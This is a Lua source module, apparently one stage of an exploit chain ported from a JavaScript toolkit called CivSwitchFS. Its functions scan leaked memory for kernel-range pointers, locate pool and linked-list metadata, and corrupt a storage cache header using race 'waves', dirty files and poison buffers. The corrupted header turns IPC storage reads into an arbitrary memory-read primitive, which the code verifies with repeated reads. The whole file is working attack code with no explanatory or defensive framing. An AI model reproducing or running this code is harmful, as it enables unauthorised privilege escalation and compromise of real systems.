-- fs_discovery.lua — port of CivSwitchFS src/core/helpers/discovery.mjs
-- (resolvePoolCandidates, discoverMetadataAnchors, qualifyMetadataPage,
-- verifyAddressCandidate) and scanNativeLinkBuffer from helpers/scan.mjs.
local mem = require("bl.fs_mem")
local ipc = require("bl.fs_ipc")
local planmod = require("bl.fs_plan")
local cache = require("bl.fs_cache")

local AB, RL, CP = planmod.AB, planmod.RL, planmod.CP
local M = {}

-- scanNativeLinkBuffer (scan.mjs:601-634).
function M.scanNativeLinkBuffer(buffer, bufferOffset, length, sourceAddress,
                                seed, links, seen, config)
    local firstOffset = (config.CONTROL_SIZE -
        sourceAddress % config.CONTROL_SIZE) % config.CONTROL_SIZE
    local offset = firstOffset
    while offset + 64 <= length do
        local valueBig = mem.rd64n(buffer + bufferOffset + offset)
        if valueBig > 0x100000000 and valueBig < 0x8000000000 and
           valueBig % config.CONTROL_SIZE == 0 then
            if math.abs(valueBig - seed) < 0x2000000 then
                local zeroTail = true
                for t = 8, 56, 8 do
                    if mem.rd64n(buffer + bufferOffset + offset + t) ~= 0 then
                        zeroTail = false break
                    end
                end
                local source = sourceAddress + offset
                local key = ("%x:%x"):format(source, valueBig)
                if not seen[key] then
                    seen[key] = true
                    links[#links + 1] = { source = source, value = valueBig,
                                          zeroTail = zeroTail }
                end
            end
        end
        offset = offset + config.CONTROL_SIZE
    end
    return links, seen
end

-- resolvePoolCandidates (discovery.mjs:64-149).
function M.resolvePoolCandidates(S, seed, sourceLinks, outputBuf, label, input)
    local config = input.config
    local addressPlan = input.addressPlan
    local links = { unpack(sourceLinks) }
    local captures = { { address = seed, length = 0x500000 } }
    local seen = {}
    for _, l in ipairs(links) do
        seen[("%x:%x"):format(l.source, l.value)] = true
    end

    for refinement = 0, config.MAX_POOL_REFINEMENT_READS do
        local bounds = RL.derivePoolBounds(links, seed,
                                           { controlSize = config.CONTROL_SIZE })
        if #bounds.candidates == 0 then
            return { ok = true, candidates = {}, links = #links,
                     refinementReads = refinement }
        end
        if #bounds.candidates <= config.MAX_POOL_ANCHOR_CANDIDATES then
            return { ok = true, candidates = bounds.candidates,
                     links = #links, refinementReads = refinement }
        end
        if refinement == config.MAX_POOL_REFINEMENT_READS then
            return { ok = true, candidates = bounds.candidates,
                     unresolved = true, links = #links,
                     refinementReads = refinement }
        end
        local readStart = RL.choosePoolRefinementStart(bounds, links, captures,
            addressPlan.addressBias, config.ROOT_CAPTURE_CHUNK, refinement,
            { controlSize = config.CONTROL_SIZE,
              maxPoolCandidates = config.MAX_POOL_ANCHOR_CANDIDATES })
        if readStart == nil then
            return { ok = true, candidates = bounds.candidates,
                     unresolved = true, links = #links,
                     refinementReads = refinement }
        end
        local chunkWindow = { start = readStart,
                              end_ = readStart + config.ROOT_CAPTURE_CHUNK }
        local chunkRead = cache.readFsAddressBytes(S, {
            config = config, addressPlan = addressPlan,
            candidateHandle = input.candidateHandle,
            address = readStart, length = config.ROOT_CAPTURE_CHUNK,
            outputBuf = outputBuf, allowedWindow = chunkWindow })
        if not chunkRead.ok then
            return { ok = false, continueSeed = chunkRead.fatal == nil,
                     error = chunkRead.error }
        end
        links, seen = M.scanNativeLinkBuffer(chunkRead.buffer,
            chunkRead.bufferOffset or 0, config.ROOT_CAPTURE_CHUNK, readStart,
            seed, links, seen, config)
        captures[#captures + 1] = { address = readStart,
                                    length = config.ROOT_CAPTURE_CHUNK }
    end
    local finalBounds = RL.derivePoolBounds(links, seed,
        { controlSize = config.CONTROL_SIZE })
    return { ok = true, candidates = finalBounds.candidates, unresolved = true,
             links = #links,
             refinementReads = config.MAX_POOL_REFINEMENT_READS }
end

-- discoverMetadataAnchors (discovery.mjs:151-334).
function M.discoverMetadataAnchors(S, seedPlan, label, input)
    local config = input.config
    local addressPlan = seedPlan
    local metadataAnchorChecks = input.metadataAnchorChecks or 0
    if metadataAnchorChecks >= config.MAX_METADATA_ANCHOR_CHECKS then
        return { ok = true, anchors = {}, continueSeed = false,
                 capReached = true, addressPlan = addressPlan,
                 metadataAnchorChecks = metadataAnchorChecks }
    end
    local seed = seedPlan.target
    local sourceLength = 0x500000
    local sourceEnd = seed + sourceLength
    if seed % config.CONTROL_SIZE ~= 0 or sourceEnd >= 0x8000000000 then
        return { ok = false, continueSeed = true,
                 error = "seed capture bounds are not canonical/aligned",
                 addressPlan = addressPlan }
    end
    local captureBuf = mem.allocPage(config.ROOT_CAPTURE_CHUNK + 0x2000)
    local links, seen = {}, {}
    local sourceWindow = { start = seed, end_ = sourceEnd }
    for chunkIndex = 0, 0x500000 / config.ROOT_CAPTURE_CHUNK - 1 do
        local chunkAddress = seed + chunkIndex * config.ROOT_CAPTURE_CHUNK
        local chunkRead = cache.readFsAddressBytes(S, {
            config = config, addressPlan = addressPlan,
            candidateHandle = input.candidateHandle,
            address = chunkAddress, length = config.ROOT_CAPTURE_CHUNK,
            outputBuf = captureBuf, allowedWindow = sourceWindow })
        if not chunkRead.ok then
            return { ok = false, continueSeed = chunkRead.fatal == nil,
                     error = ("seed chunk %d: %s"):format(chunkIndex,
                                                          chunkRead.error),
                     addressPlan = addressPlan }
        end
        links, seen = M.scanNativeLinkBuffer(chunkRead.buffer, 0,
            config.ROOT_CAPTURE_CHUNK, chunkAddress, seed, links, seen, config)
    end
    if #links == 0 then
        return { ok = true, anchors = {}, continueSeed = true,
                 poolCandidates = 0, externalLinkChecks = 0,
                 addressPlan = addressPlan,
                 metadataAnchorChecks = metadataAnchorChecks }
    end

    local poolResult = M.resolvePoolCandidates(S, seed, links, captureBuf,
        label, { config = config, addressPlan = addressPlan,
                 candidateHandle = input.candidateHandle })
    if not poolResult.ok then
        return { ok = false, continueSeed = poolResult.continueSeed,
                 error = poolResult.error, addressPlan = addressPlan,
                 metadataAnchorChecks = metadataAnchorChecks }
    end
    if #poolResult.candidates == 0 then
        return { ok = true, anchors = {}, continueSeed = true,
                 poolCandidates = 0, nativeLinks = poolResult.links,
                 refinementReads = poolResult.refinementReads,
                 externalLinkChecks = 0, poolCandidatesVisited = 0,
                 addressPlan = addressPlan,
                 metadataAnchorChecks = metadataAnchorChecks }
    end

    local anchors, anchorSeen = {}, {}
    local externalLinkChecks = 0
    local poolCandidatesVisited = 0
    for poolIndex = 1, #poolResult.candidates do
        if metadataAnchorChecks >= config.MAX_METADATA_ANCHOR_CHECKS then
            break
        end
        poolCandidatesVisited = poolIndex
        local poolStart = poolResult.candidates[poolIndex]
        local anchorAddress = poolStart + 0x3a00000
        if anchorAddress >= 0x100000000 and anchorAddress < 0x8000000000 then
            local alignedStart = seedPlan.addressBias +
                math.floor((anchorAddress - seedPlan.addressBias) /
                           config.ROOT_CAPTURE_CHUNK) * config.ROOT_CAPTURE_CHUNK
            local anchorOffset = anchorAddress - alignedStart
            local anchorLength = anchorOffset + 0x1000
            local anchorWindow = { start = alignedStart,
                                   end_ = alignedStart + anchorLength }
            metadataAnchorChecks = metadataAnchorChecks + 1
            externalLinkChecks = externalLinkChecks + 1
            local linkReadA = cache.readFsAddressBytes(S, {
                config = config, addressPlan = addressPlan,
                candidateHandle = input.candidateHandle,
                address = alignedStart, length = anchorLength,
                outputBuf = captureBuf, allowedWindow = anchorWindow })
            if linkReadA.ok then
                local linkReadB = cache.readFsAddressBytes(S, {
                    config = config, addressPlan = addressPlan,
                    candidateHandle = input.candidateHandle,
                    address = alignedStart, length = anchorLength,
                    outputBuf = captureBuf, allowedWindow = anchorWindow })
                if linkReadB.ok then
                    local nextA = AB.readU64LEn(linkReadA.bytes, anchorOffset)
                    local previousA = AB.readU64LEn(linkReadA.bytes, anchorOffset + 8)
                    local extentA = AB.readU64LEn(linkReadA.bytes, anchorOffset + 16)
                    local nextB = AB.readU64LEn(linkReadB.bytes, anchorOffset)
                    local previousB = AB.readU64LEn(linkReadB.bytes, anchorOffset + 8)
                    local extentB = AB.readU64LEn(linkReadB.bytes, anchorOffset + 16)
                    local stableLink = nextA == nextB and previousA == previousB
                                      and extentA == extentB
                    if stableLink then
                        local externalLink = RL.parseExternalLink(
                            linkReadA.bytes, anchorOffset, anchorAddress)
                        if externalLink then
                            local mw = RL.metadataWindowFromNext(externalLink.next_)
                            if mw and mw.anchorOffset + 16 <= mw.length then
                                local anchorKey = ("%x:%x"):format(mw.address,
                                                                   anchorAddress)
                                if not anchorSeen[anchorKey] then
                                    anchorSeen[anchorKey] = true
                                    anchors[#anchors + 1] = {
                                        poolStart = poolStart,
                                        nodeAddress = anchorAddress,
                                        next_ = externalLink.next_,
                                        extent = externalLink.extent,
                                        window = mw }
                                end
                            end
                        end
                    end
                end
            end
        end
    end
    return { ok = true, anchors = anchors, continueSeed = #anchors == 0,
             capReached = poolCandidatesVisited < #poolResult.candidates and
                 metadataAnchorChecks >= config.MAX_METADATA_ANCHOR_CHECKS,
             poolCandidates = #poolResult.candidates,
             poolCandidatesVisited = poolCandidatesVisited,
             externalLinkChecks = externalLinkChecks,
             nativeLinks = poolResult.links,
             refinementReads = poolResult.refinementReads,
             addressPlan = addressPlan,
             metadataAnchorChecks = metadataAnchorChecks }
end

-- qualifyMetadataPage (discovery.mjs:336-420).
function M.qualifyMetadataPage(S, anchor, label, pointerTargets, input)
    local config = input.config
    local addressPlan = input.addressPlan
    local page = anchor.window.address
    local alignedTargets = { unpack(pointerTargets) }
    alignedTargets[#alignedTargets + 1] = math.floor(page / config.CONTROL_SIZE)
        * config.CONTROL_SIZE
    local okPlan, plan = pcall(CP.buildLowerWindowPlan, page,
        addressPlan.storageSize, config.ROOT_CAPTURE_CHUNK, alignedTargets)
    if not okPlan then return { ok = false, continueScan = true,
                                addressPlan = addressPlan } end
    local encoding = ipc.checkAddressHeaderEncoding(S, plan.bytes,
                                                    input.savedHandle)
    if not encoding.ok then
        return { ok = false, continueScan = true, addressPlan = addressPlan }
    end
    local window = anchor.window
    if window.anchorOffset < 0 or window.anchorOffset + 16 > window.length or
       page < 0x100000000 or page + window.length >= 0x8000000000 then
        return { ok = false, continueScan = true, addressPlan = addressPlan }
    end
    local ordinaryBuf = mem.allocPage(config.CONTROL_SIZE + 0x2000)
    local pageBufA = mem.allocPage(config.CONTROL_SIZE + 0x2000)
    local pageBufB = mem.allocPage(config.CONTROL_SIZE + 0x2000)
    mem.fill(ordinaryBuf, 0xA5, window.length)
    local ordinaryRead = ipc.ipcStorageRead(S, input.storageHandle,
        plan.readOffset, window.length, ordinaryBuf)
    if ordinaryRead.error ~= 0 then
        return { ok = false, continueScan = false,
                 error = "ordinary metadata control=" ..
                         mem.hex32(ordinaryRead.error),
                 addressPlan = addressPlan }
    end
    if not mem.hasByteDifferent(ordinaryBuf, window.length, 0xA5) then
        return { ok = false, continueScan = false,
                 error = "ordinary metadata control remained poison",
                 addressPlan = addressPlan }
    end

    local headerCopy = cache.installAddressHeader(S, {
        config = config, REQ = input.REQ,
        G = input.G or (input.addressCopy and input.addressCopy.G),
        addressCopy = input.addressCopy,
        candidateHandle = input.candidateHandle,
        candidateCacheNeedsRetirement = input.candidateCacheNeedsRetirement,
        copyWavesTotal = input.copyWavesTotal,
        dirtyFilePath = input.dirtyFilePath,
        dirtyWriteBuf = input.dirtyWriteBuf, dirtyWritePkt = input.dirtyWritePkt,
        gates = input.gates, pinPkt = input.pinPkt, pktBuf = input.pktBuf,
        rawScheduling = input.rawScheduling, rootSession = input.rootSession,
        savedHandle = input.savedHandle, sendIndices = input.sendIndices,
        triggerHandle = input.triggerHandle, waveData = input.waveData,
        waveExtra = input.waveExtra, wavesJoined = input.wavesJoined,
        wavesStarted = input.wavesStarted, workerResources = input.workerResources,
        workerStateSafe = input.workerStateSafe,
        fragmentBufs = input.fragmentBufs, triggerBuf = input.triggerBuf,
        analysis = input.analysis, shouldStop = input.shouldStop,
        desiredBytes = plan.bytes,
        stageName = "cache-metadata-page-" .. tostring(input.metadataPageProbes) })
    local addressCopy = headerCopy.addressCopy
    if not headerCopy.ok then
        return { ok = false, continueScan = false,
                 error = "metadata page header copy failed",
                 addressCopy = addressCopy, addressPlan = addressPlan }
    end
    addressPlan = plan
    local pageWindow = { start = page, end_ = page + window.length }
    local pageReadA = cache.readFsAddressBytes(S, {
        config = config, addressPlan = addressPlan,
        candidateHandle = input.candidateHandle,
        address = page, length = window.length, outputBuf = pageBufA,
        allowedWindow = pageWindow })
    if not pageReadA.ok then
        return { ok = false, continueScan = pageReadA.fatal == nil,
                 error = pageReadA.error, addressCopy = addressCopy,
                 addressPlan = addressPlan }
    end
    local pageReadB = cache.readFsAddressBytes(S, {
        config = config, addressPlan = addressPlan,
        candidateHandle = input.candidateHandle,
        address = page, length = window.length, outputBuf = pageBufB,
        allowedWindow = pageWindow })
    if not pageReadB.ok then
        return { ok = false, continueScan = pageReadB.fatal == nil,
                 error = pageReadB.error, addressCopy = addressCopy,
                 addressPlan = addressPlan }
    end
    local expectedNode = anchor.nodeAddress
    local firstA = AB.readU64LEn(pageReadA.bytes, window.anchorOffset)
    local previousA = AB.readU64LEn(pageReadA.bytes, window.anchorOffset + 8)
    local firstB = AB.readU64LEn(pageReadB.bytes, window.anchorOffset)
    local previousB = AB.readU64LEn(pageReadB.bytes, window.anchorOffset + 8)
    local stableAnchor = firstA == firstB and previousA == previousB
    local reciprocalAnchor = firstA == expectedNode and
        previousA == expectedNode and firstB == expectedNode and
        previousB == expectedNode
    local ordinaryFirst = mem.rd64n(ordinaryBuf + window.anchorOffset)
    local ordinaryPrevious = mem.rd64n(ordinaryBuf + window.anchorOffset + 8)
    local ordinaryAnchorDiffers = ordinaryFirst ~= expectedNode or
                                  ordinaryPrevious ~= expectedNode
    return { ok = stableAnchor and reciprocalAnchor and ordinaryAnchorDiffers,
             continueScan = true, plan = plan, page = page, window = window,
             addressCopy = addressCopy, addressPlan = addressPlan }
end

-- verifyAddressCandidate (discovery.mjs:422-475).
function M.verifyAddressCandidate(S, plan, label, index, input)
    local config = input.config
    local addressPlan = plan
    local ordinaryBuf = mem.allocPage(config.CONTROL_SIZE + 0x2000)
    mem.fill(ordinaryBuf, 0xA5, config.CONTROL_SIZE)
    local ordinaryReply = ipc.ipcStorageRead(S, input.storageHandle,
        plan.readOffset, config.CONTROL_SIZE, ordinaryBuf)
    if ordinaryReply.error ~= 0 then
        return { verified = false, continueScan = false,
                 addressPlan = addressPlan, addressCopy = input.addressCopy }
    end
    local headerCopy = cache.installAddressHeader(S, {
        config = config, REQ = input.REQ,
        G = input.G or (input.addressCopy and input.addressCopy.G),
        addressCopy = input.addressCopy,
        candidateHandle = input.candidateHandle,
        candidateCacheNeedsRetirement = input.candidateCacheNeedsRetirement,
        copyWavesTotal = input.copyWavesTotal,
        dirtyFilePath = input.dirtyFilePath,
        dirtyWriteBuf = input.dirtyWriteBuf, dirtyWritePkt = input.dirtyWritePkt,
        gates = input.gates, pinPkt = input.pinPkt, pktBuf = input.pktBuf,
        rawScheduling = input.rawScheduling, rootSession = input.rootSession,
        savedHandle = input.savedHandle, sendIndices = input.sendIndices,
        triggerHandle = input.triggerHandle, waveData = input.waveData,
        waveExtra = input.waveExtra, wavesJoined = input.wavesJoined,
        wavesStarted = input.wavesStarted,
        workerResources = input.workerResources,
        workerStateSafe = input.workerStateSafe,
        fragmentBufs = input.fragmentBufs, triggerBuf = input.triggerBuf,
        analysis = input.analysis, shouldStop = input.shouldStop,
        desiredBytes = plan.bytes,
        stageName = "cache-address-" .. tostring(index) })
    local addressCopy = headerCopy.addressCopy
    if not headerCopy.ok then
        return { verified = false, continueScan = false,
                 addressPlan = addressPlan, addressCopy = addressCopy }
    end
    local addressBufA = mem.allocPage(config.CONTROL_SIZE + 0x2000)
    local addressBufB = mem.allocPage(config.CONTROL_SIZE + 0x2000)
    mem.fill(addressBufA, 0xA5, config.CONTROL_SIZE)
    mem.fill(addressBufB, 0x5A, config.CONTROL_SIZE)
    local readA = ipc.ipcStorageRead(S, input.candidateHandle, plan.readOffset,
        config.CONTROL_SIZE, addressBufA)
    local readB = ipc.ipcStorageRead(S, input.candidateHandle, plan.readOffset,
        config.CONTROL_SIZE, addressBufB)
    local stable = readA.error == 0 and readB.error == 0 and
        mem.buffersEqual(addressBufA, addressBufB, config.CONTROL_SIZE)
    local differsFromControl = readA.error == 0 and
        not mem.buffersEqual(addressBufA, ordinaryBuf, config.CONTROL_SIZE)
    local changedFromPoison = readA.error == 0 and
        mem.hasByteDifferent(addressBufA, config.CONTROL_SIZE, 0xA5)
    local linkHead = (readA.error == 0) and mem.rd64n(addressBufA) or 0
    local linkHeadShape = linkHead == 0 or
        (linkHead >= 0x100000000 and linkHead < 0x8000000000 and
         linkHead % 0x4000 == 0)
    return { verified = stable and differsFromControl and changedFromPoison and
                       linkHeadShape,
             continueScan = readA.error == 0 and readB.error == 0,
             addressPlan = addressPlan, addressCopy = addressCopy }
end

return M
